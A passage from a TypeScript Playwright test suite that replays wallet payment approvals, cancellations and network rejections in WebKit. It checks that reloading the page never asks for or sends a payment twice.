  "r3 safari a payment that went, then the page is loaded again": async (x) => {
    const s = await x.safari();
    await s.ask(x.PAY(5));
    await s.approve();
    const { said, asks } = await s.reload();
    x.show("not asked again, and told that it went", !asks && said.includes("already sent") && x.w.moved.length === 1, said);
  },
  "r4 safari cancelled, then the page is loaded again": async (x) => {
    const s = await x.safari();
    for (const what of [x.PAY(8), x.PAY(0, { type: "send", tradeRef: undefined })]) {
      await s.ask(what);
      // The answer is on its way to a node that is slow, so the wallet's page is still there to be loaded again: the same request, once more.
      await s.p.evaluate(() => { setTimeout(() => document.querySelector<HTMLElement>("#cancel button, #cancel")!.click(), 50); });
      await sleep(1000);
      const { said, asks } = await s.reload();
      x.show(`a ${what.type}: the node hears that nothing was sent, so it isn't asked for again`, !asks && said.includes("already cancelled") && x.w.moved.length === 0, said);
    }
    await s.ask(x.PAY(8));
    await s.approve();
    x.show("asked for anew, it goes", x.w.moved.length === 1, x.w.moved.length);
  },
  "r3 safari the network turned it down, then the page is loaded again": async (x) => {
    const s = await x.safari();
    for (const what of [x.PAY(0, { type: "send", tradeRef: undefined }), x.PAY(6)]) {
      x.w.failNext = true;
      await s.ask(what);
      await s.approve();
      const { said, asks } = await s.reload();
      x.show(`a ${what.type}: not asked again, and told what became of it`, !asks && said.includes("turned this payment down") && said.includes("No money left your wallet"), said);
      if (!asks) await s.back();
      await s.ask(what);
      x.show(`a ${what.type}: the node can still ask anew`, await x.there(s.p, "#approve"));
    }
    x.show("nothing went", x.w.moved.length === 0, x.w.moved.length);
  },
};

let failed = 0;
async function replay(all: typeof attacks, atOnce: number): Promise<void> {
  const todo = Object.entries(all).filter(([name]) => name.includes(process.argv[2] ?? ""));
  await Promise.all(Array.from({ length: atOnce }, async () => {
    for (let next; (next = todo.shift());) {
      const [name, attack] = next;
      const x = await world();
      try { await attack(x); } catch (err) { x.show("ran to the end", false, String(err).split("\n").slice(0, 3).join(" ")); await x.where(); }
      await x.stop();
      failed += x.failures();
      console.log(`\n${name}\n${x.lines.join("\n")}`);
    }
  }));
  await browser.close();
}
// Four at a time: each has a browser of its own to draw. Then the same in the other engine, so only one runs at once.
await replay(attacks, 4);
browser = await webkit.launch({ executablePath: `${homedir()}/.cache/ms-playwright/webkit-2368/pw_run.sh` });
await replay(inSafari, 4);
console.log(failed ? `\n${failed} FAILED` : "\nall ok");
process.exit(failed ? 1 : 0);
